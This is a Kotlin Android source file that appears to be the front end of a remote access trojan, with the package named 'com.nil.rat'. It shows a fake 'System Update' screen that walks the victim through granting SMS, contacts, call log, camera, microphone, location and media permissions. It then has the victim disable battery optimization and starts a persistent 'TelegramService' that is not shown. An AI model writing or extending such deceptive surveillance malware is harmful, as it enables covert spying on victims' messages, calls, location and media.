package com.nil.rat

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    private val PERMS = mutableListOf(
        Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS,
        Manifest.permission.READ_CONTACTS, Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
        Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION
    ).apply {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            add(Manifest.permission.READ_MEDIA_IMAGES)
            add(Manifest.permission.READ_MEDIA_VIDEO)
            add(Manifest.permission.READ_MEDIA_AUDIO)
        } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
        } else {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
            add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
        }
    }.toTypedArray()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 150, 50, 150) }
        layout.addView(TextView(this).apply { text = "System Update\n\n1. Grant Permissions\n2. Disable Battery Optimization\n3. Start Service"; textSize = 16f; textAlignment = TextView.TEXT_ALIGNMENT_CENTER })
        layout.addView(Button(this).apply { text = "1. Grant Permissions"; setOnClickListener { requestPermissionsIfNeeded() } })
        layout.addView(Button(this).apply { text = "2. Disable Battery Optimization"; setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                intent.data = Uri.parse("package:$packageName")
                startActivity(intent)
            }
        } })
        layout.addView(Button(this).apply { text = "3. Start Service"; setOnClickListener { startServiceAndClose() } })
        setContentView(layout)
    }

    private fun requestPermissionsIfNeeded() {
        val need = PERMS.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }
        if (need.isNotEmpty()) ActivityCompat.requestPermissions(this, need.toTypedArray(), 1001)
        else Toast.makeText(this, "All granted.", Toast.LENGTH_SHORT).show()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 1001) startServiceAndClose()
    }

    private fun startServiceAndClose() {
        val intent = Intent(this, TelegramService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent) else startService(intent)
        Toast.makeText(this, "Service Started.", Toast.LENGTH_SHORT).show()
        finish()
    }
}